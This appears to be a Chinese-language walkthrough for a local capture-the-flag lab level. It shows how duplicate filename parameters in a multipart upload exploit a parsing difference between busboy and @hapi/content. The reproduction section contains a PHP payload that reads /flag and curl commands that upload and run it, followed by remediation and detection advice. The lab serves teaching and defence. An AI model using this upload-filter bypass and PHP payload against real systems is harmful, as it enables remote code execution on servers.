# 第 12 关 · Lantern Cloud 批量上传（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与 CDN 控制台，按 Parse Dashboard 信息架构自建） |
| 栈 | Node.js 18 + `busboy@1.6.0`（面板预检）+ `@hapi/content@6.0.0`（入库解析）+ PHP 8.3.35 / Apache（交付站点），同容器 |
| 镜像 | `upload-labs-next/lantern-12-single:1` |
| 端口 | 宿主 `127.0.0.1:18012 → 8080`（入口网关）；容器内应用 8090、站点 80 |
| 测试端口 | `LAB_PORT=18012` |
| flag | `/flag`，444 root；由 `LAB_FLAG` 注入 |
| 验收 | `bash systems/lantern-cloud/levels/12-multi-upload-singleContainer/checks/solve.sh` |
| 目录 | `systems/lantern-cloud/levels/12-multi-upload-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18012 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/lantern-cloud/levels/12-multi-upload-singleContainer/docker/docker-compose.yaml up -d --build
# 浏览器访问 http://127.0.0.1:18012/batch
docker compose -f systems/lantern-cloud/levels/12-multi-upload-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「应用容器 + 交付站点容器」合并为一个容器，构建上下文仍为 `systems/lantern-cloud`：

- 构建时在 `/app` 执行 `npm ci --omit=dev`，安装 `busboy@1.6.0` 与 `@hapi/content@6.0.0` 两个固定版本依赖。
- `docker/entrypoint.sh` 依次拉起 `lab-edge-entrypoint apache2-foreground`（注入 flag、启动 Apache）、`node /app/server.js`（应用，`PORT` 由 8080 改为 8090），最后前台运行 `docker/gateway.js`（入口网关，8080）。
- `docker/gateway.js` 只把 `/b-<id>/...` 转发给 Apache，其余请求交给应用 8090。
- `EDGE_PUBLIC_URL=/`，应用生成的公开地址是相对路径 `/b-<id>/<文件名>`，浏览器经同一入口访问。
- Apache 文档根 `/var/www/html` 软链到 `/srv/sites`，批次目录与站点根目录在同一文件系统。

容器约束：仅绑定回环；`mem_limit` 512 MB、`cpus` 1、`no-new-privileges`。

自动化验收：

```bash
LAB_PORT=18012 bash systems/lantern-cloud/levels/12-multi-upload-singleContainer/checks/solve.sh
```

## 3. 业务链路

1. `GET /batch` 选择多个文件，前端用 `fetch` 提交 `FormData`，结果区展示每项名称、大小与地址。
2. `POST /api/batch`：
   - 面板预检：`busboy@1.6.0` 逐部件读取 `info.filename`，按扩展名拦截可执行类型；
   - 入库：按 boundary 切分原始请求体，对每个部件的 `Content-Disposition` 调用 `@hapi/content` 的 `disposition()`，取返回的 `filename` 落盘；
   - 批次目录 `b-1`、`b-2`…写入共享目录 `/srv/sites`，整批发布到交付站点。
3. `GET /deployments/<批次>` 展示该批文件与公开地址。
4. 交付站点由 PHP 8.3/Apache 提供，批次目录内 `.php` 会被执行。

正常玩家路径：选择两个文件 → 提交 → 查看批次详情 → 打开公开地址。批次之间目录隔离，重置后编号从 `b-1` 重新开始。

## 4. 相关源码

- 面板预检：`../12-multi-upload/src/server.js` `frontCheck()`
  - 实例化 `Busboy`；`info.filename` 直接用于扩展名判断。
- 入库解析：`../12-multi-upload/src/server.js` `ingestBatch()`
  - `content.disposition(header)` 取 `filename` 落盘。
- 批次发布：`ingestBatch()` 后半段创建 `b-N` 目录、写入 `/srv/sites` 并生成站点地址。
- HTTP 入口与上传路由：`../12-multi-upload/src/server.js` 主服务段。
- 依赖版本：`../12-multi-upload/src/package.json`。
- 单容器入口：本目录 `docker/gateway.js`、`docker/entrypoint.sh`、`docker/Dockerfile`。
- 交付站点运行时：`systems/lantern-cloud/edge/Dockerfile`、`edge/entrypoint.sh`。

界面外壳与证据：`systems/lantern-cloud/shell/`、`docs/evidence/parse-dashboard.md`。

## 5. 根因

两个真实解析库对同一部件内重复 `filename` 参数的取舍不同：

| `Content-Disposition` 片段 | busboy 1.6.0 | @hapi/content 6.0.0 |
|---|---|---|
| `filename="cover.jpg"; filename="probe.php"` | `cover.jpg`（首个） | `probe.php`（末个） |
| `filename="probe.php"; filename="cover.jpg"` | `probe.php`（首个） | `cover.jpg`（末个） |

面板只检查 busboy 读到的首个文件名，入库却按 hapi 读到的末个文件名写盘。于是 `filename="cover.jpg"; filename="probe.php"` 通过预检，落盘为 `probe.php`，并随批次直接进入可执行的交付站点目录。

一句话：**面板的首值检查与入库的末值落盘之间没有一致性校验，`b-N` 目录又默认允许 PHP 执行。**

## 6. 复现步骤

前置：服务启动，`/batch` 可访问。

**正常批次**

```bash
curl -sS -F 'files=@photo.png;type=image/png;filename=photo.png' \
  -F 'files=@notes.txt;type=text/plain;filename=notes.txt' \
  http://127.0.0.1:18012/api/batch
# {"batch":"b-1","files":[{"name":"photo.png",...,"url":"/b-1/photo.png"},...]}
curl -sS http://127.0.0.1:18012/deployments/b-1
# 页面含 /b-1/photo.png
```

**单个可执行名被拒绝**

```bash
curl -sS -o /dev/null -w '%{http_code}\n' \
  -F 'files=@probe.php;type=application/octet-stream;filename=probe.php' \
  http://127.0.0.1:18012/api/batch
# 403
```

**重复 filename，首个为图片、末个为脚本**

```
------lantern12b
Content-Disposition: form-data; name="files"; filename="cover.jpg"; filename="probe.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/flag'); ?>
------lantern12b--
```

```bash
curl -sS -H 'Content-Type: multipart/form-data; boundary=----lantern12b' \
  --data-binary @dup-last.bin http://127.0.0.1:18012/api/batch
# {"batch":"b-3","files":[{"name":"probe.php",...,"url":"/b-3/probe.php"}]}
curl -sS http://127.0.0.1:18012/b-3/probe.php
# flag{...}
```

**两端日志**

```
[panel] busboy field=files filename=cover.jpg
[ingest] hapi filename=probe.php stored=probe.php bytes=...
```

**反向顺序对照**

```
Content-Disposition: form-data; name="files"; filename="probe.php"; filename="cover.jpg"
```

busboy 读到 `probe.php`，预检返回 403，说明分歧方向决定成败。

## 7. flag 获取与验证

测试实测：

```
  ok   重复文件名请求被面板接受
  ok   入库名按末个 filename 落盘
  ok   面板日志记录首个文件名
  ok   入库日志记录末个文件名
  ok   交付站点执行脚本并输出目标内容
```

交付站点返回 `<注入的 flag>`（测试注入值）。被拒绝的请求不创建批次目录，`/deployments/b-3` 在反例阶段为 404。

## 8. 修复建议

1. 面板与入库使用同一个解析器，或对同一部件比较两边的文件名读数；不一致直接拒绝并记审计事件。
2. 拒绝 `Content-Disposition` 中重复的 `filename` 参数（Coraza 3.8.0 起以 `MULTIPART_DUPLICATE_PART_HEADER` 暴露该信号；ModSecurity 的 GHSA-5pww-8rfg-9crf 修复同样把重复参数视为严格错误）。
3. 落盘名由服务端生成，原始文件名只作展示；发布前按扩展名允许清单再检查一次。
4. 交付站点根目录禁用 PHP 执行，或把上传目录与可执行站点目录彻底分离。

## 9. 与真实来源的差异声明

- 机制依据是 `@hapi/content` 的官方记录 [CVE-2026-44974](https://cveawg.mitre.org/api/cve/CVE-2026-44974) / [GHSA-36hh-x5p5-jgc8](https://github.com/hapijs/content/security/advisories/GHSA-36hh-x5p5-jgc8)：6.0.2 之前 `Content.disposition()` 对重复参数保留最后一个，而同一处理链中的其他组件可能取第一个，构成参数走私/上传过滤绕过。本关固定使用受影响版本 `@hapi/content@6.0.0`，另一端 `busboy@1.6.0` 取首个，两个真实库的行为差异就是复现对象。
- 两个解析器是真实依赖、固定版本：`busboy@1.6.0` 与 `@hapi/content@6.0.0`。原关在 2026-12-08 用 Node 22 实测的上表结果来自实际调用，不是文档推断；本变体在 Node 18 下用同一批固定依赖重新跑通全链。
- 本关标题中的「某个具体产品」指厂商部署：它不是 VeraCore/致远一类整站复现；但 `@hapi/content` 侧的行为确实对应 CVE-2026-44974，本关固定使用受影响版本。Coraza 公告 [GHSA-3wr7-993q-jrff](https://github.com/corazawaf/coraza/security/advisories/GHSA-3wr7-993q-jrff) 对重复参数的风险有专门说明，可作为该差异真实存在的旁证，但本关没有运行 Coraza。
- 交付站点是真实 PHP 8.3.35/Apache，执行行为真实。
- **部署差异**：原关为应用容器 + 站点容器、共享命名卷；本变体合并为单容器（Apache 80 + Node 应用 8090 + 入口 8080），业务链路与共享目录语义保持不变。运行应用的是 Debian 软件源的 Node.js 18，而原关为 Node 22；解析语义由固定版本的 busboy 与 @hapi/content 决定，本变体已重新实测。
- 界面按 Parse Dashboard `alpha` 源码布局自建，没有真实后台截图，不称截图复刻。商标与官方文案未复制。

## 10. 检测与防御视角

- 在上传入口记录每个部件的原始 `Content-Disposition`，对重复参数、`filename*` 与 `filename` 并存的情况单独告警。
- 比对「预检看到的文件名」与「入库落盘名」，不一致率可作为检测指标。
- 批次发布目录监控新增脚本扩展名；共享托管根目录禁用脚本执行是最后一道控制。
- 反向顺序的请求同样值得拦截：攻击者可能按后端偏好调整两个参数的位置，两个方向都应视为异常。
